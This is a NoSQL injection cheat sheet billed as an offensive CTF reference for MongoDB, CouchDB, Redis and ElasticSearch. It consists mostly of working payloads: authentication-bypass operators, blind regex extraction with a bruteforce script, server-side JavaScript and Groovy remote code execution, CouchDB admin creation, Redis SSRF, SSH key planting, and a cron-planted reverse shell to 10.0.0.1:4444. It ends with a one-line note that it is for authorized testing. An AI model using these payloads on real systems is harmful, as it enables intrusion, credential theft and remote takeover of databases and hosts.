# NoSQLi Master Cheatsheet — CTF Edition
> Full offensive reference · MongoDB · Redis · CouchDB · ElasticSearch

---

## TABLE OF CONTENTS
1. [MongoDB](#1-mongodb)
   - 1.1 Authentication Bypass (Parameter Pollution)
   - 1.2 Operator Injection
   - 1.3 Blind Data Extraction ($regex & Timing)
   - 1.4 Server-Side JavaScript (SSJS) Execution
   - 1.5 BSON Poisoning & Prototype Pollution
2. [CouchDB](#2-couchdb)
   - 2.1 REST API Abuses
   - 2.2 RCE via Design Documents
3. [Redis](#3-redis)
   - 3.1 SSRF to Redis (Command Injection)
   - 3.2 RCE via Lua Scripting
   - 3.3 RCE via Module Load
   - 3.4 RCE via SSH Key / Cron / Web Shell
4. [ElasticSearch](#4-elasticsearch)
   - 4.1 MVEL / Painless Scripting RCE
5. [Advanced CTF Scenarios](#5-advanced-ctf-scenarios)
   - 5.1 Bypassing String Sanitization
   - 5.2 GraphQL to NoSQLi
6. [Tooling Commands](#6-tooling-commands)

---

## 1. MongoDB

MongoDB is the undisputed king of NoSQL CTF challenges. Injections usually happen when user input is concatenated into a JSON string or passed directly as an object.

### 1.1 Authentication Bypass (Parameter Pollution)

If the backend uses `req.body` directly without schema validation (Express.js/Mongoose):

**JSON Body payload:**
```json
{"username": "admin", "password": {"$ne": ""}}
{"username": "admin", "password": {"$gt": ""}}
{"username": "admin", "password": {"$regex": "^.*"}}
{"username": {"$in": ["admin", "root"]}, "password": {"$ne": ""}}
```

**URL Encoded payload (PHP / Express parameter pollution):**
```
username=admin&password[$ne]=
username[$ne]=&password[$ne]=
```

### 1.2 Operator Injection

MongoDB has powerful query operators that can be injected if input is parsed as an object.

| Operator | Usage | Example |
|---|---|---|
| `$ne` | Not Equal | `{"$ne": 1}` |
| `$gt` / `$gte` | Greater Than | `{"$gt": ""}` |
| `$regex` | Regular Expression | `{"$regex": "^flag"}` |
| `$in` | In Array | `{"$in": ["admin", "root"]}` |
| `$exists` | Key exists | `{"$exists": true}` |
| `$where` | Execute JS | `{"$where": "this.password.length > 5"}` |

### 1.3 Blind Data Extraction ($regex & Timing)

When you have a boolean response (e.g., "Login Successful" vs "Login Failed"), you can leak the password/flag character by character.

**Regex Boolean Blind:**
```json
{"username": "admin", "password": {"$regex": "^a"}}   → False
{"username": "admin", "password": {"$regex": "^f"}}   → True
{"username": "admin", "password": {"$regex": "^fl"}}  → True
```

**Time-based Extraction (requires $where):**
```json
{"username": "admin", "$where": "this.password.match(/^flag/) ? sleep(5000) : false"}
```
*(Note: `sleep()` isn't always defined in MongoDB, so a busy loop is used instead: `var d = new Date().getTime(); while(new Date().getTime() < d + 5000);`)*

### 1.4 Server-Side JavaScript (SSJS) Execution

If `$where`, `mapReduce`, or `group` commands are vulnerable, you can execute JS on the MongoDB server. (Requires MongoDB < 4.4, or SSJS explicitly enabled).

**RCE / DoS via $where:**
```json
{"$where": "while(true){}"}
{"$where": "d=new Date;do{c=new Date;}while(c-d<5000);"}
```

**SSJS RCE (Old MongoDB <= 2.4):**
```json
{"$where": "Object.constructor('return process.mainModule.require(\"child_process\").execSync(\"id\")')()"}
```

### 1.5 BSON Poisoning & Prototype Pollution

**BSON Null Byte Poisoning:**
In some drivers (like old PHP mongo driver), keys can be truncated:
```json
{"username": "admin\u0000foo", "password": "123"}
```
Evaluates to `"username": "admin"`.

**Prototype Pollution to NoSQLi:**
If the app is vulnerable to Prototype Pollution, you can pollute MongoDB operators:
```json
{"__proto__": {"$ne": ""}}
```
This forces all queries without a specific constraint to act as `!= ""` !

---

## 2. CouchDB

CouchDB is HTTP/REST based. Injections are usually SSRF or REST API abuses.

### 2.1 REST API Abuses
If you control the path in a CouchDB request:
- `GET /db/_all_docs` -> Dumps all documents.
- `GET /_config` -> Dumps server config (may have creds).
- `PUT /_users/org.couchdb.user:admin` -> Create an admin user!

### 2.2 RCE via Design Documents
CouchDB allows defining Views, Lists, and Shows using JavaScript. If you can write a document, you can achieve RCE (CVE-2017-12636, CVE-2022-24706).

**Payload to create an OS process (requires admin/write auth):**
```json
{
  "_id": "_design/pwn",
  "views": {
    "exploit": {
      "map": "function(doc) { var os = require('os'); emit(null, os.exec('id')); }"
    }
  }
}
```

---

## 3. Redis

Redis has no authentication by default and runs in memory. Typically exploited via SSRF or CRLF injection.

### 3.1 SSRF to Redis (Command Injection)
If you can send HTTP requests to `127.0.0.1:6379`, use HTTP/CRLF to execute Redis commands.

```http
gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aINFO%0d%0a
```
Or via HTTP POST with CRLF:
```
POST / HTTP/1.1
Host: 127.0.0.1:6379

SET pwn "malicious_data"
```

### 3.2 RCE via Lua Scripting
Redis `EVAL` command evaluates Lua.
```redis
EVAL "return {1,2,3}" 0
# Sandbox bypasses existed in older Redis versions (e.g., CVE-2015-4304).
```

### 3.3 RCE via Module Load
Redis 4.x+ allows loading external modules (`.so` files).
If you can write a file (via SLAVEOF / REPLICAOF from a rogue server), you can load a C module that executes commands.
```redis
MODULE LOAD /tmp/exp.so
system.exec "id"
```
*(Tool: Rogue-Redis-Server)*

### 3.4 RCE via SSH Key / Cron / Web Shell

If Redis runs as root, write to `/root/.ssh/authorized_keys`:
```redis
CONFIG SET dir /root/.ssh/
CONFIG SET dbfilename authorized_keys
SET pwn "\n\nssh-rsa AAAAB3N...\n\n"
SAVE
```

Write to crontab:
```redis
CONFIG SET dir /var/spool/cron/
CONFIG SET dbfilename root
SET pwn "\n\n* * * * * root bash -c 'sh -i >& /dev/tcp/10.0.0.1/4444 0>&1'\n\n"
SAVE
```

---

## 4. ElasticSearch

### 4.1 MVEL / Painless Scripting RCE
ElasticSearch uses scripts for search aggregation. Older versions (CVE-2014-3120, CVE-2015-1427) allowed Java execution via MVEL/Groovy.

**Groovy RCE (CVE-2015-1427):**
```json
{
  "script_fields": {
    "exploit": {
      "script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"
    }
  }
}
```

**Painless Scripting (Modern ES):**
Painless is sandboxed, but look for bypasses or info leaks if you can submit scripts.
```json
{
  "script": {
    "source": "Debug.explain(doc['password'])"
  }
}
```

---

## 5. Advanced CTF Scenarios

### 5.1 Bypassing String Sanitization
App logic:
```javascript
if (typeof req.body.username === 'string' && req.body.username.includes("$")) return 403;
```
Bypass: Pass an array or object!
```json
{"username": ["$ne", ""], "password": "123"}
{"username": {"$gt": ""}}
```

### 5.2 GraphQL to NoSQLi
GraphQL arguments mapped directly to MongoDB queries.
Query:
```graphql
query {
  user(username: { ne: "random" }, password: { regex: "^flag{" }) {
    id
    token
  }
}
```
If the backend resolver does:
```javascript
UserModel.findOne(args)
```
You get an instant NoSQLi via GraphQL!

---

## 6. Tooling Commands

```bash
# NoSQLMap
python nosqlmap.py -u "http://TARGET/login"

# PayloadAllTheThings NoSQLi lists in Burp Intruder
# https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection

# Redis Rogue Server (For Module RCE)
git clone https://github.com/n0b0dyCN/redis-rogue-server
python3 redis-rogue-server.py --rhost TARGET --rport 6379 --lhost YOUR_IP --lport 4444

# Regex Bruteforcer Script (Python snippet)
import requests, string
url = "http://TARGET/login"
chars = string.ascii_letters + string.digits + "{}_-"
flag = "^flag{"
while True:
    for c in chars:
        payload = {"username": "admin", "password": {"$regex": flag + c}}
        r = requests.post(url, json=payload)
        if "Success" in r.text:
            flag += c
            print(f"Flag so far: {flag}")
            break
```

---
*Built for high-level CTF use. All payloads are for authorized security testing only.*
